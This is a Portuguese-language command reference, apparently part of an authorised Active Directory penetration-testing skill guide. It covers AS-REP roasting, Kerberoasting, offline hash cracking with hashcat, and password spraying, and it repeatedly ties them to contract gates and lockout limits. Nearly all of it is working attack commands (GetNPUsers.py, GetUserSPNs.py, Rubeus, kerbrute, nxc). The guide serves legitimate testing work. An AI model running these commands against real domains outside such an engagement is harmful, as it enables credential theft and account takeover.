# Roasting, quebra offline e spraying: comandos

Serve aos passos 6 e 7 do `SKILL.md`. Roasting depende de "Dados e credenciais"; spraying depende de "Tentativas de autenticação" com lista de contas. Os gates estão no `SKILL.md`.

## AS-REP roast

Contas com pré-autenticação desabilitada devolvem um AS-REP cifrado com a chave da conta. Não é tentativa de login e não incrementa `badPwdCount`.

```bash
# Sem credencial, com a lista de nomes já confirmada (lista enviada ao KDC: gate de coleta em escala):
GetNPUsers.py corp.local/ -usersfile contas-sem-preauth.txt -no-pass -dc-ip <dc> -format hashcat -outputfile asrep.txt
# Com credencial, o LDAP indica as contas:
GetNPUsers.py corp.local/<user>:'<senha>' -request -dc-ip <dc> -format hashcat -outputfile asrep.txt
# equivalente: nxc ldap <dc> -u <user> -p '<senha>' --asreproast asrep.txt
```

## Kerberoast

Qualquer usuário autenticado pode pedir ticket de serviço para qualquer SPN. Peça para as contas que importam ao caminho, não para todas:

```bash
GetUserSPNs.py corp.local/<user>:'<senha>' -dc-ip <dc>                                  # só lista
GetUserSPNs.py corp.local/<user>:'<senha>' -dc-ip <dc> -request-user <conta_svc> -outputfile kerb.txt
# todas de uma vez (mais volume no DC): acrescente -request no lugar de -request-user
# equivalente: nxc ldap <dc> -u <user> -p '<senha>' --kerberoasting kerb.txt
# Windows: Rubeus.exe kerberoast /user:<conta_svc> /outfile:kerb.txt
```

O prefixo do hash diz o tipo de cifra: `$krb5tgs$23$` é RC4, `$17$` e `$18$` são AES.

## Quebra offline

Acontece na máquina de ataque e não toca o alvo. O arquivo de hashes é dado do cliente: guarde e descarte conforme "Dados e credenciais".

```bash
hashcat -m 18200 asrep.txt <wordlist>                     # AS-REP
hashcat -m 13100 kerb.txt  <wordlist> -r <regra>          # TGS RC4
hashcat -m 19700 kerb.txt  <wordlist>                     # TGS AES256 (19600 para AES128)
```

No Kali, `rockyou.txt` vem compactado em `/usr/share/wordlists/`; o arquivo de regras `best64.rule` do hashcat 6 chama-se `best66.rule` no 7. Combine o orçamento de quebra (tempo ou tamanho da lista) antes de começar: "não quebrou em N horas com a lista X" é o resultado registrável.

A senha quebrada vale uma validação na conta dona, somada ao saldo:

```bash
getTGT.py corp.local/<conta_svc>:'<senha_quebrada>' -dc-ip <dc>
```

## Spraying

Uma senha, a lista de contas do contrato, uma rodada por janela de observação. Antes de cada rodada: leia `badPwdCount` das contas da lista (comando em [enumeracao.md](enumeracao.md)), retire as que estão a menos da margem combinada do `lockoutThreshold` e some as linhas no saldo.

```bash
kerbrute passwordspray -d corp.local --dc <dc> contas-permitidas.txt '<senha_do_teste>'
nxc smb <dc> -u contas-permitidas.txt -p '<senha_do_teste>' --continue-on-success
```

- `contas-permitidas.txt` é a lista do contrato, não a saída da enumeração.
- Com uma senha só, `nxc` faz uma tentativa por conta. Com arquivo de senhas ele testa o produto cartesiano; `--no-bruteforce` muda para pares linha a linha. Não passe arquivo de senhas.
- `kerbrute passwordspray` gera falha de pré-autenticação (evento 4771 no DC em vez de 4625) e conta para o bloqueio do mesmo jeito.
- Pare a rodada ao primeiro `STATUS_ACCOUNT_LOCKED_OUT` ou `KDC_ERR_CLIENT_REVOKED` e avise o contato do contrato.
- A próxima rodada só depois da janela de observação inteira (`Reset account lockout counter after`), se o contrato permitir mais de uma.

Não há comando inverso para uma tentativa: o contador zera sozinho após a janela ou após um login correto do dono.
